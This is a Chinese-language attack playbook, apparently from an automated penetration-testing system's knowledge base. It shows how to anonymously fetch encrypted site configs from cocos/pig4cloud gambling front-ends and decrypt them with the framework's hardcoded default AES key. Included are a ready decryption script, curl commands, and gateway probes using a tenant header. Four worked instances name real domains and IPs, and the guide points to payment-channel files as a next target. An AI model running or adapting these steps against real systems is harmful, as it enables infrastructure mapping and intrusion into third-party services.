# cocos /cocos/config_data.json 非预期下发 + pig4cloud 默认密钥解密

## 前置条件
- 目标为 cocos 系站群前端（Vite 打包；首页引用 /assets/theme-0/chunk-closure-startup.<hash>.js）
- 能直连目标出网（本机若有 HTTP 代理导致 200 变 403/502，加 --noproxy '*' 或走源站 IP + --resolve 固定 SNI）
- Python3 + pycryptodome（或等价的 openssl enc -aes-128-ecb）

## 步骤 1：零凭据取加密站点配置
```bash
curl -sk --noproxy '*' \
  "https://<TARGET_HOST>/cocos/config_data.json?timestamp=$(date +%s%3N)" \
  -o config_data.json
# 判据：HTTP 200、content-type: application/json、body 是纯 base64 字符串（无引号/无 JSON 结构），约 3~9KB
# ?timestamp= 仅用于破缓存，服务端不校验；不带该参数同样可读
```

## 步骤 2：定位解密密钥（前端 bundle 硬编码，pig4cloud 框架默认值）
```bash
curl -sk --noproxy '*' \
  "https://<TARGET_HOST>/assets/theme-0/chunk-closure-startup.<hash>.js" -o bundle.js
grep -o 'ossDecrypt' bundle.js | head
# 在 ossDecrypt 附近找 key 构造，典型形态是 atob 分段拼接：
#   window.atob('dGhhbmtzLH'+'BpZzRjbG91'+'ZA==')   ==>  "thanks,pig4cloud"
# 该值是 pig4cloud 脚手架默认密钥，不是每站独立随机；同套系统可直接硬编码复用。
# bundle 若做了 obfuscator.io 字符串数组混淆，用「obfuscator.io 字符串数组还原 + 前端 AES 密钥派生还原」条目里的 deobfuscate-io-string-array.js 还原字符串表后再找 ossDecrypt。
```

## 步骤 3：AES-128-ECB / PKCS7 解密
```python
#!/usr/bin/env python3
# aes_ecb_dec.py  usage: python3 aes_ecb_dec.py config_data.json
import base64, json, sys
from Crypto.Cipher import AES

KEY = b"thanks,pig4cloud"          # 16 字节 => AES-128-ECB（pig4cloud 框架默认）

raw = open(sys.argv[1], "rb").read().strip()
raw = raw.replace(b"-", b"+").replace(b"_", b"/")     # 兼容 URL-safe base64
ct = base64.b64decode(raw)
pt = AES.new(KEY, AES.MODE_ECB).decrypt(ct)

pad = pt[-1]
if 0 < pad <= 16:                  # PKCS7 去填充
    pt = pt[:-pad]

cfg = json.loads(pt)               # 解不出 JSON 就说明 key/密文格式不对
print(json.dumps(cfg, ensure_ascii=False, indent=2))
```

## 步骤 4：判据（三条同时成立才算成功）
1. 解出的明文长度 = 密文长度 - (1~16) 字节填充，且 100% 可打印 UTF-8；
2. JSON 可解析，含稳定字段：`api_domain[]`、`oss_domain[]`、`web_bucket_url[]`、`tg_domain{botId,tgDomain}`、`siteCode`、`issuedTime`（本类目标 api_domain 约 5~15 条、oss/lobby 域名约 15 条）；
3. 抽 1~3 个 api_domain 直连探活，`GET https://<api_domain>/hall/` 返回网关 JSON 即证明清单真实。典型回显：
   `{"msg":"Failed to obtain server, please try again(error: <hex>)","err_code":41000,"time":0,"code":0,"version":""}`
   注意：err_code 41000 是网关应用层「取不到后端 server」，**不是 WAF 拦截**，说明域名确实是后端网关入口。

## 步骤 5：解出之后怎么用（同后端测绘，别跑偏）
- `api_domain[]` 全部做 `/hall/` 探活，确认是同一套后端的多个入口（同一错误码/同一 version 字段即为同一集群）；
- `siteCode` 是租户标识，后续 `/hall/api/*` 带请求头 `siteCode: <code>` 用它；
- `web_bucket_url[]` 常为双桶镜像（阿里云 OSS accelerate + AWS S3 ap-east-1），可作为同文件的备用来源；
- 只跟主站及其同源后端，不要顺着 oss_domain/lobby 域名去打弱关联子站、第三方、CDN、供应商。

## 失败常见原因
| 现象 | 原因 / 处理 |
|---|---|
| 解出乱码（非 UTF-8） | key 用错。同一前端通常有两套密钥：sign/请求加密用站点自签 key（AES-CBC，IV 常为 16 位数字串），**oss 配置解密**用 pig4cloud 默认 key。必须取 ossDecrypt 引用的那把；用 sign 密钥族解本密文必为乱码 |
| base64 解不开 / 长度非 16 倍数 | body 可能带引号、换行或 URL-safe 字符（- _），先 strip() 并替换成 + /；也可能是 gzip 未解压 |
| 填充值不在 1~16 | 密文被截断或返回的其实是 HTML 错误页，检查 content-type 与 body 首字节 |
| 200 但 body 为空 / 403 | 本机代理污染，加 `--noproxy '*'`，或 `--resolve <host>:443:<源站IP>` 直连源站 |
| 改了 hash 后 404 | chunk 文件名带构建 hash，必须从首页 HTML 里实际引用处取 |
| 默认 key 试不通 | 该站可能改过默认值：回 bundle 里搜 `ossDecrypt` / `pig4cloud` / `config_data` 三个关键字附近 200 字节内的 atob/字符串拼接 |

---

# 实例二：146.103.79.17（siteCode 1386，WG-lobby 站群前端静态承载机）

> task#164 / finding_id=1181，2026-11-10 02:32–02:45 UTC 实测。curl 8.x `--noproxy '*' --http1.1` 直连；openssl 3.5.5 与 node crypto 双实现离线复解；产物 /root/artex/data/tasks/164/i53126/（cd2.hdr / cd2.bin / cd3.bin / out_aes-128-*.bin / oss_siteurlconfig.json / RESULT_inventory.md）

## 1) 取件与判真
```bash
curl -sk --noproxy '*' --http1.1 -A "$UA" -m 30 -D cd2.hdr -o cd2.bin \
  "https://<TARGET_HOST>/cocos/config_data.json?timestamp=$(date +%s%3N)"
```
回显（关键头原文）：
```
HTTP/1.1 200 OK
Content-Type: application/json
Content-Length: 7256
x-oss-request-id: 6AF2826BD14BBC373341B549
x-oss-object-type: Normal
x-oss-storage-class: Standard
x-oss-server-time: 1
ETag: "FCA2051BE95992A46E7F26C1C9E5EBFF"
Content-MD5: /KIFG+lZkqRufybByeXr/w==
Last-Modified: Wed, 28 Oct 2026 07:00:11 GMT
```
判真要点（比"200 即泄露"更硬）：
- `x-oss-object-type: Normal` + `ETag` + `Content-MD5`（base64 解码 = 正文 md5 `fca2051be95992a46e7f26c1c9e5ebff`）⇒ **对象级静态提供**，不是桶级通配 200，也不是伪造响应；
- 两次独立采样（cd2.bin / cd3.bin）md5 恒为同一值 ⇒ 稳定可复现；
- 另有等价来源：页面 SSR 内嵌 `window.self.LOBBY_SITE_CONFIG.ossGetSiteUrlConfig.data.data`，与 HTTP 取到的对象**逐字节相同**（均 7256B）⇒ 双来源交叉验证。

## 2) 四模式解密矩阵（本实例踩过的坑）
密文 base64 -d 后 5440B（16×340，无盐无头），实测：

| 模式 | 结果 |
|---|---|
| AES-128-CBC + ZeroPadding | 5440B 全垃圾（UTF-8 pos17 即非法） |
| AES-128-CBC + PKCS7 | 逐字节同上（CBC 两变体同废） |
| AES-128-ECB + ZeroPadding | 5436B 可读 JSON（尾 4×0x00） |
| **AES-128-ECB + PKCS7** | **5436B 合法 JSON（尾 4×0x04，pad 严格成立）** |

```bash
base64 -d < cd2.bin > ct.bin     # 5440B
openssl enc -d -aes-128-ecb -K $(printf 'thanks,pig4cloud' | xxd -p) -nopad -in ct.bin -out pt.bin
python3 -c "b=open('pt.bin','rb').read();p=b[-1];print(p, b[-p:]==bytes([p])*p);open('pt.json','w').write(b[:-p].decode())"
# → 4 True
```
结论：oss 配置走 `ossDecryptBytes`（ECB + PKCS7），**不需要 IV**；卡点既不在 key/iv，也不在 obfuscator 字符串表轮转。CBC 解出乱码不等于 key 错。

## 3) ★最重要的判据：先确认这台机器的定位（静态承载 vs 网关）
```python
import json, re
o = json.load(open('pt.json'))
print(len(o), o['siteCode'])
print('api_domain', len(o['api_domain']))
print('lobby_domain', len(o['lobby_domain']))
IN_SCOPE = [u for u in o['api_domain'] + o['lobby_domain']
            if re.search(r'(?<![\d.])(146\.103\.79\.17|146\.103\.79\.12|146\.103\.79\.20|157\.185\.143\.95)(?![\d])', u)]
print('IN_SCOPE', IN_SCOPE)
```
本实例结果：27 键 / siteCode=1386 / api_domain 15 条 / lobby_domain 15 条 / **IN_SCOPE = []**。
⇒ 在测 IP 全部不在 api_domain、lobby_domain 内 ⇒ 这些机器只是前端静态承载机，不是 WG-lobby 网关；此前对 `/hall/api` 的 **310B SPA 判型属"打错 Host"的假阴性**（真网关要么用解出的 api_domain 域名，要么用正确 vhost Host，见 kb#1105）。
**以后凡是拿到 config_data.json，第一件事就是做这个 IN_SCOPE 匹配，再决定打哪个入口。**

## 4) 泄露内容规模（本实例）
一条零凭据 GET 回吐 **105 条基础设施主机名**：
- `api_domain[15]`（与 combo_domain / web_domain / h5_domain 逐元素相同）：`*.gbhhdjsym071501~08.cc`、`*.xrpuu.com`、`objlnm.iubhc.com`、`*.azurefd.net`
- `lobby_domain / oss_domain / non_ma_domain[15]`（同一组，含 3 台自有 IP 直连入口）
- `hotfix_domain[15]`、`download_domain[15]`
- `web_bucket_url[2]`：阿里云 OSS accelerate 桶 + AWS S3 ap-east-1 镜像桶（oss_url 一字不差）
- `commonOssBucket` / `commonOssDomain`、`gossipOssCommonDomainConfig`（origin + 5 个 gossip 域）、`tg_domain{botId,tgDomain}`、`reportUrl["https://*.lunamon.net"]`、`logReportUrl[3]`
- 另由明文直接扩出**同主体自有主机**（非 CDN 边缘，可直连判活）：`146.103.80.82:5002`（lobby+oss）、`146.103.79.171`（hotfix）、`146.103.79.113:5001`（download）

## 5) 边界（如实）
- 本文件**不含** sign_key / secret / password / token / accesskey（八类关键词 0 命中），不直接触达余额或提现 ⇒ 按 info-expose / medium 登记，不评 high；
- 但若同桶存在 finance 静态件（同族的 `payTypeV4/default.json` 等，见 kb#795/kb#800），同一把默认钥匙即可解开——那是通向资金渠道契约的最短路径；
- 明文里 `pay_domain=[]` 而 `pay_domain_switch_status=1` 说明充值域走其它下发口，不要据此判断"没有充值"。

---

# 实例三：pk177.win / 5r.game 双域同模板（siteCode 2860 / 3120）

> task#194 / finding_id=1417（verdict=verified，status=confirmed），2026-11-10 16:20–16:22 UTC，ARTEX 执行节点（Linux，python3.13 + pycryptodome + curl），串行 ≥2s，全程零账号零 Cookie 零 token。

## 背景
两域前端同一模板、共用静态资源域；pk177.win 托管于 Aliyun OSS，5r.game 前置 Cloudflare（回源 OSS），巴基斯坦市场 PKR 计价。两域各自的 `/cocos/config_data.json` 都匿名 200。

## 步骤 1：两域零凭据取密文
```
GET /cocos/config_data.json HTTP/2
Host: pk177.win
User-Agent: curl/8.x
Accept: */*
→ HTTP/2 200
  server: AliyunOSS
  content-type: application/json
  x-oss-object-type: Normal
  x-oss-request-id: 6AF3443E...
  <2904 字节 base64 文本>
```
```
GET /cocos/config_data.json HTTP/2
Host: 5r.game
Accept: */*
→ HTTP/2 200
  server: cloudflare          ← 前置 CF，仍带 OSS 回源头
  x-oss-object-type: Normal
  content-length: 3200
  <3200 字节 base64 文本>
```
要点：换 CDN（Cloudflare 前置）不改变暴露面——回源仍是 OSS，`x-oss-object-type: Normal` 仍在，说明是对象级静态提供，不是桶级通配 200。

## 步骤 2：pig4cloud 默认密钥解密（与实例一/二同一把钥匙）
```python
import base64, json
from Crypto.Cipher import AES
ct = base64.b64decode(open('raw/pk177.win_config.json','rb').read().strip())
pt = AES.new(b'thanks,pig4cloud', AES.MODE_ECB).decrypt(ct)   # 无 IV
p = pt[-1]; pt = pt[:-p] if 1 <= p <= 16 and pt[-p:] == bytes([p])*p else pt
print(json.dumps(json.loads(pt), ensure_ascii=False, indent=2))
```

## 步骤 3：解出内容（两域各一份，实测）
- **pk177.win（siteCode 2860）**
  - `api_domain` = `https://js.pk177.win`、`https://a771kp.pk177.vip`、`https://fast.pk177.win`、`https://jsd.pk177.win`
  - `oss_domain` 6 条、`hotfix_domain` 2 条、`web_bucket_url` 双桶（OSS accelerate + S3 accelerate）
  - `pay_domain=[]`、`pay_domain_switch_status=1`（空域但开关为 1，≠ 没有充值）
  - `tg_domain.botId=7972461870`
- **5r.game（siteCode 3120）**
  - `api_domain` 6 条（含 `https://js.5rgame.vip`、`https://js.5r.game`）
  - `commonOssBucket=https://sweykpro.pubs3static.com`
  - `commonOssDomain=[https://pubsgppp.c1oudfront.com]`
  - `gossipOssCommonDomainConfig.origin=fxx1nf-cgdata-ppp.s3.ap-east-1.amazonaws.com`

## 步骤 4：判据（三条同时成立）
1. HTTP 200 + `content-type: application/json` + 纯 base64 文本（无 JSON 结构、无引号），2.9KB / 3.2KB 量级；
2. `x-oss-object-type: Normal` + `x-oss-request-id` 在场 ⇒ 对象级静态件；
3. AES-128-ECB(key=b"thanks,pig4cloud") 去 PKCS7 后可 `json.loads`，且含 `siteCode` / `api_domain[]` / `web_bucket_url[]` / `tg_domain`。

## 差异点（vs 实例一/二）
- **同运营方判据**：两域 `siteCode` 不同（2860 / 3120），但 `commonOssBucket`、`logReportUrl`、`tg_domain.botId` 完全相同 ⇒ 白标站群模板级缺陷，不是单站配置疏漏；一条泄露可横向覆盖同运营方全部站点。
- **CDN 前置不设防**：5r.game 走 Cloudflare 仍匿名下发，别因为看到 `server: cloudflare` 就放弃测试。

## 失败常见原因
| 现象 | 原因 / 处理 |
|---|---|
| 200 变 403 / 502 / 000 | 本机或平台代理污染，必须 `curl --noproxy '*'` 直连 |
| 解出乱码 | key 用错：这是 ossDecrypt 的 pig4cloud 默认 key；站点自签 sign 用 AES-CBC + 16 位数字 IV，解不开本条 |
| 长度非 16 倍数 | body 带引号/换行/URL-safe 字符；先 strip，再把 `-_` 换成 `+/`，补 `=` |
| 404 / 310B text/html | 打错到 SPA 前端域或路径拼错；确认是 `/cocos/config_data.json` |

## 边界
本实例只证「匿名可读 + 默认密钥可解」；解出的 `pay_domain=[]` 不等于无充值链路（开关为 1，充值域走其它下发口），未做建单/回调/余额操作。

---

# 实例四：中文域名站 xn--4kqa8276ca.xn--oyr82nirffst.ivuys.cn（siteCode 1522）

> task#247 / finding_id=3229（verdict=verified，status=confirmed），2026-11-12 20:25–20:30 UTC，ARTEX 执行节点（Linux，python3.13 + pycryptodome 4.4.0 + curl），10+ 发串行间隔 ≥2s，全程零账号 / 零 Cookie / 零 token / 零签名 query。

## 1) 取件与硬判真（ETag == 正文 md5）
```bash
curl -sk --noproxy '*' -D headers_config.txt -o config_data.json \
  "https://<TARGET_HOST>/cocos/config_data.json" -A "$ARTEX_UA"
md5sum config_data.json
```
```
HTTP/2 200
content-type: application/json
content-length: 6528
x-oss-request-id: 6AF620B92E3907353413E9CD
x-oss-object-type: Normal
x-oss-storage-class: Standard
etag: "DCEB60A4EE5C38DFAAA6EE2C88AE1BC6"
last-modified: Wed, 11 Nov 2026 07:00:05 GMT
```
本地 `md5sum` = `dceb60a4ee5c38dfaaa6ee2c88ae1bc6`，与 ETag 完全一致 ⇒ **对象级静态件**，排除桶通配 200 与伪造响应。body 为 6528B 纯 base64（无引号、无 JSON 结构）。

## 2) 解密回显
```
CT_LEN 4896 multiple16 True
PAD 4 valid True
PT_LEN 4892
JSON OK, keys: 27
```
与实例二相同的 ECB/PKCS7 严格成立（pad=4 且尾 4 字节同为 0x04）⇒ 就是这把框架默认钥匙，不是巧合。

## 3) 解出内容（siteCode=1522，issuedTime=2026-11-11 15:00:04）
- `api_domain` / `combo_domain` / `web_domain` / `h5_domain` 同 10 条：`b237jdre1r.apeir820hd465.xyz`、`153.43.236.131`、`d31bwid0q7iyna.cloudfront.net`、`iltf7j72z4.wangsu20dh27.cc`、`knsiha.duppers.space`、`8dsel58ivr.apeir820hd464.xyz`、`153.43.235.128`、`d5o43r5afjrnw.cloudfront.net`、`z6srkqc0eb.wangsu20dh28.cc`、`ksnhisa.nanloveyu.top`
- `lobby_domain` / `non_ma_domain` / `oss_domain` 同 15 条（含自有 IP:port 直连入口，如 `153.43.236.131:5030`、`34.96.216.21:2020`、`35.220.242.84:2020`、`35.241.105.155:2020`、`153.43.25.48:5029`）
- `hotfix_domain` 10 条
- `web_bucket_url` + `oss_url` 双桶：`https://8tbujn-1522-ppp.oss-accelerate.aliyuncs.com/cocos/config_data.json`、`https://54bxcm-1522-ppp.s3.ap-east-1.amazonaws.com/cocos/config_data.json`
- `tg_domain` = `{"botId":"7972461870","tgDomain":"https://pisua.uuwtg.com"}`
- `reportUrl` = `["https://*.lunamon.net"]`、`logReportUrl` 3 条
- `commonOssBucket` = `https://sweykpro.pubs3static.com`、`commonOssDomain` = `["https://pubsgppp.c1oudfront.com"]`、`gossipOssCommonDomainConfig.origin` = `fxx1nf-cgdata-ppp.s3.ap-east-1.amazonaws.com`

★ `commonOssBucket` / `commonOssDomain` / `tg_domain.botId` 三项与实例三的 pk177.win(2860) / 5r.game(3120) **完全相同** ⇒ 同运营方、同模板，模板级缺陷。

## 4) 清单真实性：10/10 api_domain 串行探活
```bash
for U in <api_domain 列表>; do
  curl -sk --noproxy '*' -m 20 -A "$UA" -w 'HTTP=%{http_code} SIZE=%{size_download}\n' "$U/hall/"
  sleep 2.2
done
```
10/10 全部 `HTTP=200 SIZE=125 content-type: application/json`：
```json
{"msg":"Failed to obtain server, please try again(error: b9c88bc0bbc3e321)","err_code":41000,"version":"","code":0,"time":0}
```
落点指纹分三类：`server: gocache` + `x-cache-status: MISS`（apeir*）、`x-cache: Miss from cloudfront`（CloudFront 2 条）、`server: ESA` + `via: ens-cache*`（阿里云 ESA 2 条）、`via: PS-SIN-01RKJ185 / jp184`（源 IP 直连与网宿）。
⇒ 10 个入口为同一 hall-api 集群；`err_code 41000` 是网关应用层取不到后端 server，**不是 WAF**。

## 5) 在测主机定位（阴性/阳性对照，关键方法论）
本机（`xn--4kqa8276ca.xn--oyr82nirffst.ivuys.cn`）命中 `lobby_domain` / `non_ma_domain` / `oss_domain`，**`api_domain` 零命中**。四条请求一律同响应：
```
/hall/api/finance/payCategoryChannelList
/hall/api/gohal/staffAllV3
/hall/api/nonexist_rand_9f2a        ← 随机阴性对照
/hall/
→ HTTP/2 404, content-type: text/html, content-length: 310, server: Tengine, x-oss-object-type: Normal
  body 为同一段 SPA index HTML
```
⇒ 对前端域打 `/hall/api` 得到的 310B 是「打错 Host」假阴性：真实接口与随机不存在路径的响应**完全不可区分**，零信息量。别据此判断「接口不存在」。

## 6) ★真网关租户路由打通（本实例最有复用价值的探针）
```bash
# 不带租户头
GET /hall/api/finance/payCategoryChannelList HTTP/2
Host: b237jdre1r.apeir820hd465.xyz
→ HTTP/2 200, 125B
{"err_code":41000,"msg":"Failed to obtain server, please try again(...)","code":0,"version":"","time":0}

# 加请求头 siteCode: 1522
GET /hall/api/finance/payCategoryChannelList HTTP/2
Host: b237jdre1r.apeir820hd465.xyz
siteCode: 1522
→ HTTP/2 200, 145B
{"time":0,"code":-1,"version":"","err_code":410099,
 "msg":"The current device has been logged out, please log in again(error: 2f0ed56f0e635544)"}
```
`/hall/api/gohal/staffAllV3` 同规律（41000 → 410099）。
判读：41000 = 网关没路由到后端；410099 = 已进入业务层、卡在会话门。**err_code 由 41000 变 410099 就是「租户路由已打通」的硬判据**，比看 HTTP 状态码可靠得多。

## 7) 边界与否定
- 明文内**不含** sign_key / password / accesskey 类字段（价值在清单与 siteCode，不在凭据）；
- 桶列举已证否：OSS `/?max-keys=5` 回 452322B lobby SPA HTML（静态网站托管 index 文档，不是列举）；S3 `/?max-keys=5` 回 403 `AccessDenied`（`<Code>AccessDenied</Code>`）。**不夸大为可拖全桶**，结论严格限于已知对象键；
- 全程零账号、零 Cookie、零 token、零签名 query，未做任何登录/建单/回调/余额操作。

## 8) 产物
`/root/artex/data/tasks/247/i119553/`：`headers_config.txt`、`config_data.json`、`dec.py`、`config_plain.json`、`probe_api.sh`、`probe_api.log`、`api_*.hdr/.body`、`bucket_oss/`、`bucket_s3/`、`pt_*.json` —— 可逐发重放。

---

# 实例五：azurefd 前置域名站（siteCode 2530）

> task#248 / finding_id=3236（verdict=verified，status=confirmed），2026-11-12 20:25–20:50 UTC，ARTEX 执行节点 Windows/Git Bash，curl 8.x `-sk --noproxy '*'` 直连 + python3.13/pycryptodome。目标主站 `https://hnq8334402-g8dnb7frh0c6cpcm.a02.azurefd.net`。

## 1) 取件：CDN 前置不改变暴露面
```
GET /cocos/config_data.json?timestamp=<ms> HTTP/2
Host: <TARGET_HOST>
→ HTTP/2 200
  content-type: application/json
  content-length: 9048
  content-md5: 8LmfEYTxcLetO/fngQiG9w==                 ← base64 解码 = 正文 md5
  x-oss-meta-oss3-content-md5: f0b99f1184f170b7ad3bf7e7810886f7
  x-oss-object-type: Normal
  x-oss-request-id: 6AF620D61F19783338735FE2
  cf-ray: a59859f8bfd6dac7-AMS / cf-cache-status: HIT / age: 8475   ← 边缘是 CF/azurefd
```
★ 判真不必依赖 ETag：本实例同一对象的 `content-md5`（base64 解码）与 `x-oss-meta-oss3-content-md5` 都等于正文 md5 `f0b99f1184f170b7ad3bf7e7810886f7`。**看到 cf-ray / cf-cache-status / age 不要以为不是 OSS 对象**，认 `x-oss-request-id` / `x-oss-object-type` / `x-oss-meta-oss3-content-md5` 三个头即可。

## 2) 解密（pad 严格成立）
```
CT 6784B (16×424) → AES-128-ECB(b"thanks,pig4cloud") → PAD 6 valid True → PT 6778B → 28 键 JSON
```

## 3) 解出内容（siteCode=2530，issuedTime=2026-11-12 15:18:12，siteBucketSwitchStatus=1）
- `api_domain[5]`：同一 hall-api 集群的 5 个前端入口，混合 CloudFront 与 `*.a02.azurefd.net`
- `lobby_domain` / `web_domain` / `h5_domain` / `combo_domain` / `oss_domain` / `non_ma_domain` 各 **15 条且逐元素相同**（含 `www.*` 主域、`*.bet`/`*.com`、自有 `IP:5030` 直连入口、CloudFront、azurefd）
- `hotfix_domain[15]`、`download_domain[15]`（含 `app.*` 下载域与自有 IP:5030）
- `web_bucket_url` = `oss_url` = **双桶**：`https://<rand>-2530-ppp.oss-accelerate.aliyuncs.com/cocos/config_data.json` + `https://<rand>-2530-ppp.s3.ap-east-1.amazonaws.com/cocos/config_data.json`
- `commonOssBucket=https://sweykpro.pubs3static.com`、`commonOssDomain=["https://pubsgppp.c1oudfront.com"]`、`tg_domain={botId:"7972461870",tgDomain:"https://pisua.uuwtg.com"}`
- `pay_domain=[]` 而 `pay_domain_switch_status=1`

## 4) 清单真实性：用解出的 api_domain 反打后端网关
```
POST /hall/api/gohal/getSysInfo HTTP/2
Host: <api_domain，取 api_domain[1]>
siteCode: 2530
x-data-mode: plain
platformType: 5
currency: CNY
language: zh-CN
domain: <主站域>

{}
→ HTTP/2 200 / 8682B
  x-env-go-biz-gohal-server: 0
  x-saas-server-id: b58c75bf9-rk8lb|46552dc6171e9163d980c3de863219d2
  {"code":1,"msg":"返回成功","time":...,"data":{"token":"<guest token>","registermode":3,"site_status":0,...}}
```
⇒ 解出的 api_domain 是真网关入口。★ `getSysInfo` 返回的 token 只是**匿名 guest token**（用于派生请求加密 key），不是账号凭据，别当成"拿到身份"。

## 5) 三来源互证
主站、OSS 桶 `/cocos/config_data.json`、S3 桶 `/cocos/config_data.json` 三处内容 **md5 全为 `f0b99f1184f170b7ad3bf7e7810886f7`（均 9048B）**，逐字节相同 ⇒ 任一处可作备用来源，也用互证排除缓存投毒/伪造 200。

## 6) 同运营方判据
`commonOssBucket` / `commonOssDomain` / `tg_domain.botId` 三项与 pk177.win(2860)、5r.game(3120)、ivuys.cn(1522) 逐字相同 ⇒ 同运营方、模板级缺陷。

## 7) 边界
- 本文件**不含** sign_key/password/accesskey；sign_key 要从同桶 finance 静态件取（见 kb#795 / kb#800，本实例同站桶同样暴露）；
- 未做任何登录 / 建单 / 回调 / 余额操作；
- 产物：`/root/artex/data/tasks/248/i119565/`（`config_data.json`、`config_headers.txt`、`dec.py`、`config_plain.json`、`out/*_getsysinfo.*`）。